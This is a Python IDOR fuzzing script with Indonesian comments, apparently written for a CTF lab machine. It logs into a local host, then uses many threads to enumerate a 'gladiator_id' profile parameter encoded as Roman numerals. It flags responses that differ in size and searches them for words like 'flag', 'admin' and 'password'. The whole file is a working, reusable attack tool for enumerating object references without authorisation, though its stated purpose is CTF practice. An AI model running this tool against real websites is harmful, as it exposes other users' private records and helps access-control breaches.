#!/usr/bin/env python3
"""
IDOR Fuzzer untuk CTF - Roman Numerals Edition with Auto-Login
Fuzzing parameter dengan angka Romawi untuk find IDOR vulnerabilities
"""

import requests
import threading
import time
import re
from queue import Queue
from colorama import init, Fore, Style
from bs4 import BeautifulSoup
import sys

# Initialize colorama
init(autoreset=True)

def angka_ke_romawi(angka):
    """Konversi angka desimal ke angka Romawi"""
    if angka < 1 or angka > 3999:
        return None

    nilai = [1000, 900, 500, 400, 100, 90, 50, 40, 10, 9, 5, 4, 1]
    simbol = ['M', 'CM', 'D', 'CD', 'C', 'XC', 'L', 'XL', 'X', 'IX', 'V', 'IV', 'I']

    hasil = ''
    for i in range(len(nilai)):
        count = angka // nilai[i]
        if count:
            hasil += simbol[i] * count
            angka -= nilai[i] * count
    return hasil


def romawi_ke_angka(romawi):
    """Konversi angka Romawi ke desimal"""
    nilai_romawi = {'I': 1, 'V': 5, 'X': 10, 'L': 50, 'C': 100, 'D': 500, 'M': 1000}
    total = 0
    prev = 0

    for char in reversed(romawi):
        nilai = nilai_romawi.get(char, 0)
        if nilai < prev:
            total -= nilai
        else:
            total += nilai
        prev = nilai
    return total


class AutoLogin:
    """Handle auto-login untuk mendapatkan valid session"""

    def __init__(self, base_domain, login_url="/login.php"):
        self.base_domain = base_domain
        self.login_url = f"{base_domain}{login_url}"
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36',
            'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'Accept-Language': 'en-US,en;q=0.5',
            'Accept-Encoding': 'gzip, deflate',
            'Connection': 'keep-alive',
        })

    def get_csrf_token(self, html):
        """Extract CSRF token dari HTML"""
        # Try to find CSRF token
        patterns = [
            r'name=["\']csrf_token["\'][^>]*value=["\']([^"\']+)["\']',
            r'value=["\']([^"\']+)["\'][^>]*name=["\']csrf_token["\']',
        ]

        for pattern in patterns:
            match = re.search(pattern, html)
            if match:
                return match.group(1)

        # Try with BeautifulSoup
        try:
            soup = BeautifulSoup(html, 'html.parser')
            csrf_input = soup.find('input', {'name': 'csrf_token'})
            if csrf_input and csrf_input.get('value'):
                return csrf_input['value']
        except:
            pass

        return None

    def login(self, email, password):
        """Perform login dan return session"""
        print(f"{Fore.YELLOW}[*] Attempting auto-login...{Style.RESET_ALL}")
        print(f"    URL: {self.login_url}")
        print(f"    Email: {email}")

        try:
            # Get login page untuk ambil CSRF token
            print(f"{Fore.CYAN}[*] Getting login page...{Style.RESET_ALL}")
            resp = self.session.get(self.login_url, timeout=10)

            if resp.status_code != 200:
                print(f"{Fore.RED}[!] Failed to get login page: {resp.status_code}{Style.RESET_ALL}")
                return None

            # Extract CSRF token
            csrf_token = self.get_csrf_token(resp.text)

            if csrf_token:
                print(f"{Fore.GREEN}[+] CSRF token found: {csrf_token[:20]}...{Style.RESET_ALL}")
            else:
                print(f"{Fore.YELLOW}[!] No CSRF token found, proceeding without it{Style.RESET_ALL}")

            # Prepare login data
            login_data = {
                'email': email,
                'password': password,
            }

            if csrf_token:
                login_data['csrf_token'] = csrf_token

            # Perform login
            print(f"{Fore.CYAN}[*] Submitting login...{Style.RESET_ALL}")
            login_resp = self.session.post(
                self.login_url,
                data=login_data,
                timeout=10,
                allow_redirects=True
            )

            # Check if login successful
            print(f"    Status: {login_resp.status_code}")
            print(f"    Final URL: {login_resp.url}")

            # Check cookies
            cookies = self.session.cookies.get_dict()
            print(f"    Cookies: {list(cookies.keys())}")

            if 'PHPSESSID' in cookies:
                print(f"{Fore.GREEN}[+] Login successful! Session cookie obtained{Style.RESET_ALL}")
                print(f"    PHPSESSID: {cookies['PHPSESSID']}")

                # Verify login by checking if we're redirected to profile/arena
                if 'login' not in login_resp.url.lower():
                    print(f"{Fore.GREEN}[+] Login verified - redirected to: {login_resp.url}{Style.RESET_ALL}")
                    return self.session
                else:
                    print(f"{Fore.YELLOW}[!] Still on login page, but session cookie exists{Style.RESET_ALL}")
                    # Try to check profile page
                    test_url = f"{self.base_domain}/profile.php?gladiator_id=CDLXIV"
                    test_resp = self.session.get(test_url)
                    if 'login' not in test_resp.url.lower() and 'Gladiator Profile' in test_resp.text:
                        print(f"{Fore.GREEN}[+] Session is valid!{Style.RESET_ALL}")
                        return self.session
                    else:
                        print(f"{Fore.RED}[!] Login might have failed - check credentials{Style.RESET_ALL}")
                        return None
            else:
                print(f"{Fore.RED}[!] No session cookie received - login failed{Style.RESET_ALL}")
                print(f"    Response preview: {login_resp.text[:300]}")
                return None

        except requests.exceptions.RequestException as e:
            print(f"{Fore.RED}[!] Login error: {e}{Style.RESET_ALL}")
            return None


class IDORFuzzer:
    def __init__(self, base_url, param_name, start, end, session, threads=10, timeout=5):
        self.base_url = base_url
        self.param_name = param_name
        self.start = start
        self.end = end
        self.threads = threads
        self.timeout = timeout
        self.queue = Queue()
        self.results = []
        self.lock = threading.Lock()
        self.checked = 0
        self.total = end - start + 1
        self.session = session

    def build_url(self, romawi):
        """Build URL dengan parameter"""
        if '?' in self.base_url:
            return f"{self.base_url}&{self.param_name}={romawi}"
        else:
            return f"{self.base_url}?{self.param_name}={romawi}"

    def check_response(self, angka, romawi):
        """Check response dari setiap request"""
        try:
            url = self.build_url(romawi)
            response = self.session.get(url, timeout=self.timeout, allow_redirects=False)
            content_length = len(response.content)

            with self.lock:
                self.checked += 1
                progress = (self.checked / self.total) * 100

                # Simpan semua hasil untuk analisa size
                result = {
                    'angka': angka,
                    'romawi': romawi,
                    'status': response.status_code,
                    'length': content_length,
                    'url': url,
                    'content': response.text,
                    'headers': dict(response.headers)
                }

                # Track size untuk detect anomali
                if not hasattr(self, 'size_counts'):
                    self.size_counts = {}
                    self.baseline_size = None
                    self.all_responses = []

                # Simpan semua response untuk debugging
                self.all_responses.append(result)

                if content_length not in self.size_counts:
                    self.size_counts[content_length] = 0
                self.size_counts[content_length] += 1

                # Set baseline size (size yang paling sering muncul)
                if self.checked > 10:  # Setelah 10 request
                    most_common_size = max(self.size_counts, key=self.size_counts.get)
                    if self.baseline_size is None:
                        self.baseline_size = most_common_size
                        print(f"\n{Fore.YELLOW}[*] Baseline size detected: {self.baseline_size} bytes{Style.RESET_ALL}")

                # Tampilkan progress dengan info size
                sys.stdout.write(f"\r[{Fore.CYAN}*{Style.RESET_ALL}] Progress: {progress:.1f}% ({self.checked}/{self.total}) | Testing: {romawi:10} ({angka:4}) | Size: {content_length:6}")
                sys.stdout.flush()

                # Detect anomali berdasarkan size
                is_anomaly = False
                if self.baseline_size and content_length != self.baseline_size:
                    is_anomaly = True
                    size_diff = content_length - self.baseline_size

                    print(f"\n{Fore.GREEN}[+] ANOMALY DETECTED:{Style.RESET_ALL} {romawi} ({angka})")
                    print(f"    Size: {content_length} bytes (baseline: {self.baseline_size} bytes, diff: {size_diff:+d})")
                    print(f"    Status: {response.status_code}")
                    print(f"    URL: {url}")

                    # Cek keyword menarik
                    keywords = ['flag', 'ctf', 'admin', 'secret', 'password', 'congratulations', 'winner', 'challenge', 'VulnNyx']
                    response_text = response.text.lower()
                    found_keywords = [kw for kw in keywords if kw in response_text]
                    if found_keywords:
                        print(f"    {Fore.YELLOW}[!] Keywords found: {', '.join(found_keywords)}{Style.RESET_ALL}")

                    # Preview content
                    preview = response.text[:200].replace('\n', ' ')
                    print(f"    Preview: {preview}...")

                    self.results.append(result)

        except requests.exceptions.Timeout:
            with self.lock:
                print(f"\n{Fore.RED}[!] Timeout: {romawi} ({angka}){Style.RESET_ALL}")
        except requests.exceptions.RequestException as e:
            with self.lock:
                print(f"\n{Fore.RED}[!] Error on {romawi} ({angka}): {str(e)}{Style.RESET_ALL}")

    def worker(self):
        """Worker thread untuk fuzzing"""
        while True:
            item = self.queue.get()
            if item is None:
                break
            angka, romawi = item
            self.check_response(angka, romawi)
            self.queue.task_done()

    def fuzz(self):
        """Mulai fuzzing"""
        print(f"{Fore.CYAN}{'='*70}{Style.RESET_ALL}")
        print(f"{Fore.CYAN}IDOR FUZZER - ROMAN NUMERALS EDITION{Style.RESET_ALL}")
        print(f"{Fore.CYAN}{'='*70}{Style.RESET_ALL}")
        print(f"Target URL: {self.base_url}")
        print(f"Parameter: {self.param_name}")
        print(f"Range: {self.start} - {self.end} ({self.total} requests)")
        print(f"Threads: {self.threads}")

        # Test connection first
        print(f"\n{Fore.YELLOW}[*] Testing connection with authenticated session...{Style.RESET_ALL}")
        test_romawi = angka_ke_romawi(self.start)
        test_url = self.build_url(test_romawi)
        try:
            test_resp = self.session.get(test_url, timeout=self.timeout)
            print(f"{Fore.GREEN}[+] Connection OK{Style.RESET_ALL}")
            print(f"    Test URL: {test_url}")
            print(f"    Status: {test_resp.status_code}")
            print(f"    Size: {len(test_resp.content)} bytes")

            # Check if we're still authenticated
            if 'login' in test_resp.url.lower() or 'Login' in test_resp.text:
                print(f"{Fore.RED}[!] WARNING: Redirected to login page - session might be invalid!{Style.RESET_ALL}")
                print(f"    Final URL: {test_resp.url}")
                return
            else:
                print(f"{Fore.GREEN}[+] Session is valid - proceeding with fuzzing{Style.RESET_ALL}")

            print(f"    Content preview: {test_resp.text[:150].replace(chr(10), ' ')}...")
        except Exception as e:
            print(f"{Fore.RED}[!] Connection failed: {e}{Style.RESET_ALL}")
            return

        print(f"{Fore.CYAN}{'='*70}{Style.RESET_ALL}\n")

        # Populate queue
        for angka in range(self.start, self.end + 1):
            romawi = angka_ke_romawi(angka)
            if romawi:
                self.queue.put((angka, romawi))

        # Start worker threads
        workers = []
        for _ in range(self.threads):
            t = threading.Thread(target=self.worker)
            t.start()
            workers.append(t)

        # Wait for queue to be empty
        self.queue.join()

        # Stop workers
        for _ in range(self.threads):
            self.queue.put(None)
        for t in workers:
            t.join()

        print(f"\n\n{Fore.CYAN}{'='*70}{Style.RESET_ALL}")
        print(f"{Fore.GREEN}FUZZING COMPLETED!{Style.RESET_ALL}")
        print(f"{Fore.CYAN}{'='*70}{Style.RESET_ALL}")
        print(f"Total Checked: {self.checked}")
        print(f"Total Anomalies Found: {len(self.results)}")

        if hasattr(self, 'baseline_size') and self.baseline_size:
            print(f"Baseline Size: {self.baseline_size} bytes")
            print(f"\nSize Distribution:")
            for size, count in sorted(self.size_counts.items(), key=lambda x: x[1], reverse=True)[:10]:
                percentage = (count / self.checked) * 100
                marker = " <- BASELINE" if size == self.baseline_size else ""
                print(f"  {size:6} bytes: {count:4} times ({percentage:5.1f}%){marker}")

        if self.results:
            print(f"\n{Fore.YELLOW}ANOMALIES DETECTED (Different Size):{Style.RESET_ALL}")
            print("-" * 70)
            for r in self.results:
                diff = r['length'] - self.baseline_size if self.baseline_size else 0
                print(f"[{r['status']}] {r['romawi']:10} ({r['angka']:4}) | Size: {r['length']:6} ({diff:+6}) | {r['url']}")

            # Save to file
            with open('idor_results.txt', 'w') as f:
                f.write(f"Baseline Size: {self.baseline_size} bytes\n")
                f.write("="*70 + "\n\n")
                for r in self.results:
                    diff = r['length'] - self.baseline_size if self.baseline_size else 0
                    f.write(f"URL: {r['url']}\n")
                    f.write(f"ID: {r['romawi']} ({r['angka']})\n")
                    f.write(f"Size: {r['length']} bytes (diff: {diff:+d})\n")
                    f.write("-"*70 + "\n")

            # Save HTML content untuk review manual
            with open('idor_anomaly_content.html', 'w', encoding='utf-8') as f:
                f.write("<html><head><meta charset='utf-8'><title>IDOR Results</title></head><body>")
                for r in self.results:
                    f.write(f"<h2>ID: {r['romawi']} ({r['angka']}) - Size: {r['length']} bytes</h2>")
                    f.write(f"<p>URL: <a href='{r['url']}'>{r['url']}</a></p>")
                    f.write(f"<hr><pre>{r['content']}</pre><hr><br>")
                f.write("</body></html>")

            print(f"\n{Fore.GREEN}[+] Results saved to:{Style.RESET_ALL}")
            print(f"    - idor_results.txt (summary)")
            print(f"    - idor_anomaly_content.html (full HTML content)")
        else:
            print(f"\n{Fore.YELLOW}[!] No anomalies found. All responses have similar size.{Style.RESET_ALL}")

            # Debug: show sample responses
            if hasattr(self, 'all_responses') and len(self.all_responses) > 0:
                print(f"\n{Fore.CYAN}[DEBUG] Sample responses:{Style.RESET_ALL}")
                for r in self.all_responses[:3]:
                    print(f"  {r['romawi']} ({r['angka']}): {r['length']} bytes - {r['content'][:100].replace(chr(10), ' ')}...")

        print(f"{Fore.CYAN}{'='*70}{Style.RESET_ALL}\n")


def auto_detect_range(current_romawi):
    """Auto detect range berdasarkan ID yang ditemukan"""
    current_num = romawi_ke_angka(current_romawi)
    print(f"\n{Fore.YELLOW}[*] Current ID detected: {current_romawi} = {current_num}{Style.RESET_ALL}")

    strategies = [
        ("Narrow (±50)", max(1, current_num - 50), current_num + 50),
        ("Medium (±200)", max(1, current_num - 200), current_num + 200),
        ("Wide (1-1000)", 1, 1000),
        ("Very Wide (1-2000)", 1, 2000),
        ("Ultra Wide (1-3999)", 1, 3999),
        ("Around Current (1-500)", 1, 500),
        ("From Current (464-1000)", current_num, 1000),
    ]

    print(f"\n{Fore.CYAN}Suggested fuzzing strategies:{Style.RESET_ALL}")
    for i, (name, start, end) in enumerate(strategies, 1):
        total = end - start + 1
        est_time = (total / 10) / 60  # Estimasi waktu dengan 10 threads (requests per second)
        print(f"{i}. {name}: {start}-{end} ({total} requests, ~{est_time:.1f} min)")

    return strategies


# ===== MAIN EXECUTION =====
if __name__ == "__main__":
    print(f"""
{Fore.CYAN}╔═══════════════════════════════════════════════════════════════╗
║      IDOR FUZZER with AUTO-LOGIN - ROMAN NUMERALS TOOL       ║
║                     Author: CTF Player                        ║
╚═══════════════════════════════════════════════════════════════╝{Style.RESET_ALL}
    """)

    # Configuration
    BASE_DOMAIN = "http://192.168.56.111"
    BASE_URL = f"{BASE_DOMAIN}/profile.php"
    PARAM_NAME = "gladiator_id"
    CURRENT_ID = "CDLXIV"  # ID yang ditemukan di CTF

    # Auto-login
    print(f"{Fore.CYAN}{'='*70}{Style.RESET_ALL}")
    print(f"{Fore.CYAN}STEP 1: AUTO-LOGIN{Style.RESET_ALL}")
    print(f"{Fore.CYAN}{'='*70}{Style.RESET_ALL}")

    email = input("Enter email/username: ").strip()
    password = input("Enter password: ").strip()

    auto_login = AutoLogin(BASE_DOMAIN)
    session = auto_login.login(email, password)

    if not session:
        print(f"\n{Fore.RED}[!] Login failed. Cannot proceed with fuzzing.{Style.RESET_ALL}")
        print(f"{Fore.YELLOW}[*] Please check your credentials and try again.{Style.RESET_ALL}")
        sys.exit(1)

    print(f"\n{Fore.GREEN}[+] Ready to fuzz with authenticated session!{Style.RESET_ALL}")

    # Auto detect range
    print(f"\n{Fore.CYAN}{'='*70}{Style.RESET_ALL}")
    print(f"{Fore.CYAN}STEP 2: SELECT FUZZING RANGE{Style.RESET_ALL}")
    print(f"{Fore.CYAN}{'='*70}{Style.RESET_ALL}")

    strategies = auto_detect_range(CURRENT_ID)

    print(f"\n{Fore.YELLOW}Choose strategy (or enter custom range):{Style.RESET_ALL}")
    print(f"{Fore.CYAN}Recommended:{Style.RESET_ALL} Start with option 6 (1-500) or 7 (464-1000)")
    choice = input("Enter choice (1-7) or 'c' for custom: ").strip()

    if choice == 'c':
        start = int(input("Start number: "))
        end = int(input("End number: "))
    else:
        try:
            idx = int(choice) - 1
            start, end = strategies[idx][1], strategies[idx][2]
        except:
            print(f"{Fore.RED}Invalid choice, using narrow strategy{Style.RESET_ALL}")
            start, end = strategies[0][1], strategies[0][2]

    threads = int(input(f"Number of threads (default 10): ") or "10")

    # Start fuzzing
    print(f"\n{Fore.CYAN}{'='*70}{Style.RESET_ALL}")
    print(f"{Fore.CYAN}STEP 3: START FUZZING{Style.RESET_ALL}")
    print(f"{Fore.CYAN}{'='*70}{Style.RESET_ALL}\n")

    fuzzer = IDORFuzzer(
        base_url=BASE_URL,
        param_name=PARAM_NAME,
        start=start,
        end=end,
        session=session,
        threads=threads
    )

    try:
        fuzzer.fuzz()
    except KeyboardInterrupt:
        print(f"\n\n{Fore.RED}[!] Fuzzing interrupted by user{Style.RESET_ALL}")
        sys.exit(0)
